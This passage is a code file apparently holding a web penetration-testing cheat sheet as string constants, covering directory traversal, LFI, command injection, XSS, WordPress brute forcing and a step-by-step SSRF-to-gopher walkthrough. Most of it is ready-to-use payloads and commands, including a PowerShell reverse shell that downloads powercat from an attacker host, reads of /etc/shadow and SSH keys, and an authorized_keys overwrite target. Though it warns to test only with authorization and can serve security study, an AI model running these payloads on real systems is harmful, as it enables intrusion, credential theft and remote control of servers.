`;

directoryTraversalPayloads = `
# Basic / deep traversal
../../../../etc/passwd
../../../../../../../../etc/passwd

# Windows
..\..\..\..\Windows\System32\drivers\etc\hosts

# Legacy null byte
../../../../etc/passwd%00

# URL encoding and double encoding
%2e%2e%2f%2e%2e%2fetc/passwd
%252e%252e%252f

# Mixed encoding and obfuscation
%2e%2e/\%2e%2e/\etc/passwd
....//....//....//etc/passwd
....\/....\/....\/etc/passwd
..../..../..../..../etc/passwd
../.././../.././etc/passwd
../../../../etc//passwd
../../../../etc/./passwd
`;

directoryTraversalFiles = `
# Linux
/etc/passwd
/etc/shadow
/home/<user>/.ssh/id_rsa
/var/log/auth.log
/var/www/html/config.php

# Windows
C:\\Windows\\System32\\drivers\\etc\\hosts
C:\\inetpub\\wwwroot\\web.config
C:\\inetpub\\logs\\LogFiles\\W3SVC1\\
`;

directoryTraversalTools = `
# curl
curl "http://<IP>/index.php?page=../../../../etc/passwd"

# Burp Suite: intercept, modify the parameter, and send the payload.
`;

directoryTraversalNotes = `
# Try different traversal depths, encoded and unencoded values, and both slash styles on Windows.
# Check for ../ filtering and normalization; combine with LFI or file inclusion where applicable.
`;

  webDirectories = `
ffuf -u http://<IP>/FUZZ -w /usr/share/seclists/Discovery/Web-Content/common.txt

gobuster dir -u http://<IP> \\
-w /usr/share/wordlists/dirb/common.txt

feroxbuster -u http://<IP>
  `;

  webFiles = `
ffuf -u http://<IP>/FUZZ \\
-w /usr/share/seclists/Discovery/Web-Content/common.txt \\
-e .php,.html,.txt,.bak,.zip,.old
  `;

  // =========================================================
  // VIRTUAL HOSTS
  // =========================================================

  webVhosts = `
ffuf -u http://<IP> \\
-H "Host: FUZZ.<DOMAIN>" \\
-w /usr/share/seclists/Discovery/DNS/subdomains-top1million-5000.txt

gobuster vhost -u http://<IP> \\
-w /usr/share/seclists/Discovery/DNS/subdomains-top1million-5000.txt
  `;

  // =========================================================
  // AUTHENTICATION
  // =========================================================

  webAuthentication = `
curl -i http://<IP>/login

# Inspect:
# - Login parameters
# - Error messages
# - Username enumeration
# - Rate limiting
# - Authentication tokens
  `;

  webSessions = `
curl -I http://<IP>/login

# Inspect:
# - Set-Cookie
# - Session identifiers
# - Secure
# - HttpOnly
# - SameSite
  `;

  // =========================================================
  // PARAMETERS
  // =========================================================

  webParameters = `
ffuf -u "http://<IP>/page.php?FUZZ=test" \\
-w /usr/share/seclists/Discovery/Web-Content/burp-parameter-names.txt

arjun -u http://<IP>/page.php
  `;

  // =========================================================
  // INJECTION
  // =========================================================

  sqlInjection = `
sqlmap -u "http://<IP>/page.php?id=1" --batch

sqlmap -u "http://<IP>/page.php?id=1" \\
--dbs --batch
  `;

  osCommandConcept = `
OS command injection occurs when unsanitized input is incorporated into system commands.
A command such as git clone concatenated with user input may allow additional commands.
  `;

  osCommandDetection = `
id
whoami
hostname

# POST example
curl -X POST --data 'param=id' http://<IP>/endpoint
  `;

  osCommandEnumeration = `
# Identify operating system
git version
ver

# Distinguish CMD from PowerShell
(dir 2>&1 *\`|echo CMD);<# rem #>echo PowerShell

# Environment checks
ipconfig
ifconfig
uname -a
  `;

  osCommandSeparators = `
; ls
&& whoami
| id
& dir

# URL-encoded separators
%3B -> ;
%26%26 -> &&
%7C -> |
git;ipconfig
  `;

  osCommandBypass = `
git%3Bipconfig
cat\${IFS}/etc/passwd
echo "test"
echo test
$(whoami)
\`id\`
  `;

  osCommandExploitation = `
Archive=git;whoami
Archive=git;hostname
Archive=git;ipconfig
Archive=git;ifconfig
Archive=git;dir
Archive=git;ls -la
  `;

  osCommandReverseShell = `
IEX (New-Object System.Net.Webclient).DownloadString("http://<ATTACKER>/powercat.ps1");powercat -c <ATTACKER_IP> -p 4444 -e powershell
nc -nvlp 4444
powershell -NoP -NonI -W Hidden -Exec Bypass -Command "..."
  `;

  osCommandNotes = `
# Filters may block separators or command words. Execution context (CMD, PowerShell, Bash) matters.
# Reverse shells require outbound connectivity; test only with authorization.
  `;

  commandInjection = `
# Identify parameters that may execute system commands.

; id
| id
&& id
|| id
\`id\`
$(id)
  `;

  // =========================================================
  // XSS
  // =========================================================

  reflectedXss = `
<script>alert(1)</script>

"><script>alert(1)</script>

"><img src=x onerror=alert(1)>
  `;

  readonly xssPayloadVariants = [
    {
      title: 'HTML tags and quoted attributes',
      command: `<!-- Try only when the input is rendered as HTML -->
<script>alert('XSS')</script>
"><script>alert(1)</script>
\"><img src=x onerror=alert(1)>`
    },
    {
      title: 'Image events',
      command: `<!-- Hover proof -->
<img src=x onmouseover="alert('XSS')">

<!-- Broken-image proof -->
<img src=x onerror=alert(1)>`
    },
    {
      title: 'SVG events',
      command: `<svg onload=alert(1)></svg>
<svg/onload=alert('XSS')>`
    },
    {
      title: 'HTML5 events',
      command: `<details open ontoggle=alert(1)>test</details>
<video src=x onerror=alert(1)></video>
<input autofocus onfocus=alert(1)>`
    },
    {
      title: 'Encoded output',
      command: `<!-- Check whether entity-encoded event attributes are decoded before rendering -->
<IMG SRC=x ONERROR=&#97;&#108;&#101;&#114;&#116;(1)>`
    },
    {
      title: 'DOM and JavaScript context',
      command: `<!-- For a value inserted into an HTML fragment -->
#\"><img src=x onerror=alert(1)>

<!-- For a JavaScript string context; adapt the quote/terminator to the sink -->
';alert(1)//`
    }
  ];

  storedXss = `
# Identify persistent input fields:

- Comments
- Profiles
- Messages
- Tickets
- Usernames

Test whether supplied HTML/JavaScript is stored
and executed when the value is viewed.
  `;

  domXss = `
# Inspect JavaScript sinks:

innerHTML
outerHTML
document.write()
eval()
setTimeout()
location

# Trace user-controlled input into dangerous sinks.
  `;

  // =========================================================
  // FILE UPLOAD
  // =========================================================

  wordpressFingerprint = `
/wp-login.php
/wp-admin
/wp-content/
/wp-includes/

generator: WordPress
  `;

  wordpressWpscan = `
wpscan --url http://<IP>
wpscan --url http://<IP> -e vp,u
wpscan --url http://<IP> -e vp,u --api-token="<API_KEY>"
wpscan --url http://<IP> -e t
wpscan --url http://<IP> -e ap,at,tt,cb,dbe,u
  `;

  wordpressManual = `
curl -s -X GET "http://<IP>/" | grep plugins
curl -s -X GET "http://<IP>/" | grep -oP 'plugins/\K[^/]+' | sort -u
  `;

  wordpressXmlrpc = `
/xmlrpc.php
curl -s -X POST "http://<IP>/xmlrpc.php" -d@file.xml

<methodCall>
<methodName>wp.getUsersBlogs</methodName>
<params>
<param><value><USERNAME></value></param>
<param><value><PASSWORD></value></param>
</params>
</methodCall>
  `;

  wordpressAuthentication = `
/wp-login.php
/wp-admin
wpscan --url http://<IP> -U <USERNAME> -P <WORDLIST>
hydra -l <USERNAME> -P <WORDLIST> <IP> http-post-form "/wp-login.php:log=^USER^&pwd=^PASS^:F=Invalid username"
  `;

  wordpressPostEnumeration = `
# Review plugins/themes for vulnerabilities and check for exposed wp-config.php or backups.
# Assess authorized admin capabilities for plugin upload or theme editing.
/wp-content/plugins/
/wp-content/themes/
  `;

  wordpressWorkflow = `
1. Identify WordPress and fingerprint its components.
2. Enumerate users, plugins, and themes.
3. Research findings and check XML-RPC exposure.
4. Validate authentication only within the authorized scope.
5. Assess administrator capabilities and configuration exposure.
  `;

  uploadConcept = `
File upload vulnerabilities arise when applications accept files without sufficient validation.
Uploads may expose directory traversal, file overwrite, information disclosure, or privilege escalation.
  `;

  uploadDetection = `
# Upload a harmless file (for example, test.txt) and check whether it is stored and accessible.
# Upload the same file twice; observe errors or overwrite behavior.
# In Burp Suite, inspect the filename parameter and the response for validation clues.
  `;

  uploadFilename = `
# Filename manipulation
filename=../../../../../../../test.txt

# Check whether path components are accepted or normalized server-side.
  `;

  uploadTraversal = `
# Example overwrite target
../../../../../../../root/.ssh/authorized_keys

# Verify impact carefully; unintended overwrites can disrupt the target.
  `;

  uploadPrivilege = `
# Potential targets, only where writable and in scope
/root/.ssh/authorized_keys
/home/user/.ssh/authorized_keys
Application configuration files
Web server files

# Web services commonly run as www-data or an IIS service identity; verify permissions.
  `;

  uploadNotes = `
# Behavior depends on server-side validation and web-server permissions.
# Blind overwrites may cause downtime. Test only with explicit authorization.
  `;

  fileUpload = `
# Test:

- Extension validation
- MIME type validation
- Content validation
- Filename manipulation
- Double extensions
- Path traversal
- Server-side processing

Example:

file.php.jpg
file.phtml
file.php%00.jpg
  `;

  // =========================================================
  // LFI / RFI
  // =========================================================

  lfi = `
# Common parameters: page=, file=, path=, doc=, include=, lang=, template=

# Linux and Windows test files
http://<IP>/index.php?page=../../../../etc/passwd
http://<IP>/index.php?page=../../../../boot.ini
http://<IP>/index.php?page=../../../../../../../../Windows/System32/drivers/etc/hosts

# Typical vulnerable PHP pattern
include($_GET['page']);

# Useful files
/etc/passwd
/etc/shadow
/home/<user>/.ssh/id_rsa
/var/www/html/config.php
/var/log/apache2/access.log
C:\\Windows\\System32\\drivers\\etc\\hosts
C:\\inetpub\\wwwroot\\web.config
  `;

  lfiDetection = `
# Confirm LFI by checking whether a known local file is returned.
?page=../../../../../../../../etc/passwd
?page=../../../../../../../../boot.ini

# Common goals: read source/configuration, recover credentials, or assess wrappers and log poisoning.
  `;

  // =========================================================
  // SSRF
  // =========================================================

  ssrf = `
# Look for parameters or features that cause the server to fetch a URL.
?url=
?uri=
?path=
?dest=
?redirect=
?link=
dateserver=

# Send a URL pointing to a listener you control, reachable from the server.
nc -lnvp <LPORT>
curl -s -X POST http://<IP>:<PORT>/index.php \\
  --data-urlencode 'dateserver=http://<LHOST>:<LPORT>/ssrf-check' \\
  --data-urlencode 'date=2024-01-01'

# A received HTTP request confirms that the server made an outbound request.
# Next, request a known page on the server:
curl -s -X POST http://<IP>:<PORT>/index.php \\
  --data-urlencode 'dateserver=http://127.0.0.1/index.php' \\
  --data-urlencode 'date=2024-01-01'
# If its contents are returned, the SSRF is non-blind. Otherwise it may be blind.
# Adapt the endpoint, parameter names and addresses to the application.
  `;

ssrfRawExamples = `
# Raw HTTP comparison for an intentionally vulnerable, isolated lab only.
# Example application: POST /preview with a form field named "target".
# Configure app.lab.test, assets.lab.test and the loopback /health service in your lab.

# Baseline: fetch a controlled service expected by the feature.
POST /preview HTTP/1.1
Host: app.lab.test
Content-Type: application/x-www-form-urlencoded
Content-Length: 36
Connection: close

target=http://assets.lab.test/health

# Lab-only comparison: the same field points to a harmless loopback health endpoint.
POST /preview HTTP/1.1
Host: app.lab.test
Content-Type: application/x-www-form-urlencoded
Content-Length: 30
Connection: close

target=http://127.0.0.1/health

# A different response or a lab service log can confirm server-side fetching.
# Do not substitute admin, credential, metadata, or other sensitive endpoints.
`;

  ssrfEnumeration = `
# Compare responses for a known HTTP service and a likely closed local port.
# In this example, the application reports "Failed to connect to" for failures.
seq 1 10000 > ports.txt
ffuf -w ports.txt -u http://<IP>:<PORT>/index.php -X POST \\
  -H 'Content-Type: application/x-www-form-urlencoded' \\
  -d 'dateserver=http://127.0.0.1:FUZZ/&date=2024-01-01' \\
  -fr 'Failed to connect to'

# Results are candidates, not proof: other errors can evade the filter.
# Non-HTTP services may cause different errors even when their port is open.
# Check response bodies and repeat individual probes before drawing conclusions.

# Enumerate paths on an internal virtual host; establish its 404/403 baseline first.
ffuf -w /opt/SecLists/Discovery/Web-Content/raft-small-words.txt \\
  -u http://<IP>:<PORT>/index.php -X POST \\
  -H 'Content-Type: application/x-www-form-urlencoded' \\
  -d 'dateserver=http://dateserver.htb/FUZZ.php&date=2024-01-01' \\
  -fr 'Server at dateserver.htb Port 80'
# The filter is specific to this lab's error pages; adjust it to the target.
# The outer HTTP status may be 200 even when the internal request returned 404.
  `;

  ssrfFileAccess = `
# If the server's URL fetcher supports file://, test a known readable file.
curl -s -X POST http://<IP>:<PORT>/index.php \\
  --data-urlencode 'dateserver=file:///etc/passwd' \\
  --data-urlencode 'date=2024-01-01'

# A reflected file confirms file access through the URL fetcher.
# Access depends on supported schemes and the application process permissions.
  `;

  ssrfGopher = `
# If the fetcher supports gopher://, it may send chosen bytes to an internal TCP service.
# Example: build an HTTP POST for an authorized lab's internal login endpoint.
# The request body length is calculated in bytes and HTTP lines end with CRLF.
PAYLOAD=$(python3 -c 'from urllib.parse import quote; body = b"adminpw=example"; req = b"POST /admin.php HTTP/1.1\\r\\nHost: dateserver.htb\\r\\nContent-Type: application/x-www-form-urlencoded\\r\\nContent-Length: " + str(len(body)).encode() + b"\\r\\nConnection: close\\r\\n\\r\\n" + body; print("gopher://dateserver.htb:80/_" + quote(req, safe=""))')
curl -s -X POST http://<IP>:<PORT>/index.php \\
  --data-urlencode "dateserver=$PAYLOAD" \\
  --data-urlencode 'date=2024-01-01'

# quote() encodes the gopher payload; --data-urlencode adds the form-encoding layer.
# Support for gopher and the ability to reach the service depend on the fetcher.
# Gopherus can generate payloads for services such as SMTP, Redis and MySQL:
python2.7 gopherus.py --exploit smtp
# The original Gopherus requires Python 2; review and run legacy tools in isolation.
  `;

  ssrfBlind = `
# Blind SSRF does not return the fetched response to the user.
# Confirm the outbound request with a controlled HTTP or DNS listener.
# A callback proves a request was made, not that its response is visible.

# Compare application behavior for known open and closed local services.
# Different messages or timing can provide an indirect signal for enumeration.
# In some applications, only valid HTTP responses produce a distinct result:
# a non-HTTP service can be open but still look like a connection failure.

# If file:// is supported, compare a known existing and a nonexistent file:
file:///etc/passwd
file:///this-file-should-not-exist-ssrf-test
# A difference may reveal file existence, not necessarily file contents.
# Uniform responses do not rule out blind interactions or out-of-band effects.
  `;

  ssrfFullWalkthrough = `
# =========================================================
# FULL SSRF WALKTHROUGH - from discovery to internal access
# Target (lab example): http://<IP>:<PORT>/index.php
# Only test targets you are authorized to assess.
# =========================================================

# ---------------------------------------------------------
# STEP 1 - Baseline request with curl
# Learn the normal behavior of the "dateserver" feature before touching it.
# ---------------------------------------------------------
curl -s -i -X POST http://<IP>:<PORT>/index.php \\
  --data-urlencode 'dateserver=http://dateserver.htb/index.php' \\
  --data-urlencode 'date=2024-01-01'

# ---------------------------------------------------------
# STEP 2 - Same request, raw HTTP (Burp Suite Repeater view)
# Send the request through Burp's proxy (127.0.0.1:8080) once with curl -x,
# then edit/replay it directly in Repeater using this raw format.
# ---------------------------------------------------------
curl -s -i -x http://127.0.0.1:8080 -X POST http://<IP>:<PORT>/index.php \\
  --data-urlencode 'dateserver=http://dateserver.htb/index.php' \\
  --data-urlencode 'date=2024-01-01'

# --- Repeater: request tab ---
# POST /index.php HTTP/1.1
# Host: <IP>:<PORT>
# Content-Type: application/x-www-form-urlencoded
# Content-Length: 76
#
# dateserver=http%3A%2F%2Fdateserver.htb%2Findex.php&date=2024-01-01

# --- Repeater: response tab (baseline) ---
# HTTP/1.1 200 OK
# Content-Type: text/html; charset=UTF-8
#
# <html><body>Server at dateserver.htb Port 80</body></html>

# ---------------------------------------------------------
# STEP 3 - Prove outbound requests with a controlled listener
# Confirms the server itself makes the request (first sign of SSRF).
# ---------------------------------------------------------
nc -lnvp <LPORT>

curl -s -X POST http://<IP>:<PORT>/index.php \\
  --data-urlencode 'dateserver=http://<LHOST>:<LPORT>/ssrf-check' \\
  --data-urlencode 'date=2024-01-01'
# A GET /ssrf-check on your nc listener confirms the callback.

# ---------------------------------------------------------
# STEP 4 - Pivot to an internal/loopback target
# In Repeater, change only the "dateserver" parameter and resend.
# ---------------------------------------------------------
curl -s -i -X POST http://<IP>:<PORT>/index.php \\
  --data-urlencode 'dateserver=http://127.0.0.1/index.php' \\
  --data-urlencode 'date=2024-01-01'

# --- Repeater: request tab (modified parameter) ---
# POST /index.php HTTP/1.1
# Host: <IP>:<PORT>
# Content-Type: application/x-www-form-urlencoded
# Content-Length: 58
#
# dateserver=http%3A%2F%2F127.0.0.1%2Findex.php&date=2024-01-01

# --- Repeater: response tab (non-blind SSRF confirmed) ---
# HTTP/1.1 200 OK
# Content-Type: text/html; charset=UTF-8
#
# <html><body>Internal admin panel - restricted</body></html>
# The reflected internal content confirms the SSRF is non-blind.

# ---------------------------------------------------------
# STEP 5 - Enumerate internal ports (Burp Intruder / ffuf)
# Intruder: mark the port as a payload position, e.g.
#   dateserver=http://127.0.0.1:§8080§/&date=2024-01-01
# Load a numeric payload list (1-65535 or a common-ports list) and filter
# results by response length/status to spot open ports.
# ---------------------------------------------------------
seq 1 10000 > ports.txt
ffuf -w ports.txt -u http://<IP>:<PORT>/index.php -X POST \\
  -H 'Content-Type: application/x-www-form-urlencoded' \\
  -d 'dateserver=http://127.0.0.1:FUZZ/&date=2024-01-01' \\
  -fr 'Failed to connect to'

# ---------------------------------------------------------
# STEP 6 - Access an internal file (if file:// is supported)
# ---------------------------------------------------------
curl -s -i -X POST http://<IP>:<PORT>/index.php \\
  --data-urlencode 'dateserver=file:///etc/passwd' \\
  --data-urlencode 'date=2024-01-01'

# --- Repeater: response tab ---
# HTTP/1.1 200 OK
# Content-Type: text/html; charset=UTF-8
#
# root:x:0:0:root:/root:/bin/bash
# daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin
# ...

# ---------------------------------------------------------
# STEP 7 - Escalate to an internal service with gopher://
# Build a raw request to an internal admin login and smuggle it via gopher.
# ---------------------------------------------------------
PAYLOAD=$(python3 -c 'from urllib.parse import quote; body = b"adminpw=example"; req = b"POST /admin.php HTTP/1.1\\r\\nHost: dateserver.htb\\r\\nContent-Type: application/x-www-form-urlencoded\\r\\nContent-Length: " + str(len(body)).encode() + b"\\r\\nConnection: close\\r\\n\\r\\n" + body; print("gopher://dateserver.htb:80/_" + quote(req, safe=""))')
curl -s -i -X POST http://<IP>:<PORT>/index.php \\
  --data-urlencode "dateserver=$PAYLOAD" \\
  --data-urlencode 'date=2024-01-01'

# --- Repeater: response tab (internal POST executed via gopher) ---
# HTTP/1.1 200 OK
# Content-Type: text/html; charset=UTF-8
#
# <html><body>Welcome, admin.</body></html>

# ---------------------------------------------------------
# Summary of the chain:
# baseline -> callback confirmation -> internal pivot -> port/path
# enumeration -> file read -> internal service write via gopher.
# Adapt endpoints, parameter names and payloads to the real application.
  `;

  // =========================================================
  // API
  // =========================================================

  apiDiscovery = `
ffuf -u http://<IP>/FUZZ \\
-w /usr/share/seclists/Discovery/Web-Content/common.txt

# Look for:

/api
/api/v1
/api/v2
/swagger
/swagger.json
/openapi.json
/graphql
  `;

  apiTesting = `
# Test:

- Authentication
- Authorization
- IDOR
- HTTP methods
- Hidden parameters
- Rate limiting
- Input validation

curl -i http://<IP>/api/v1/users
  `;
}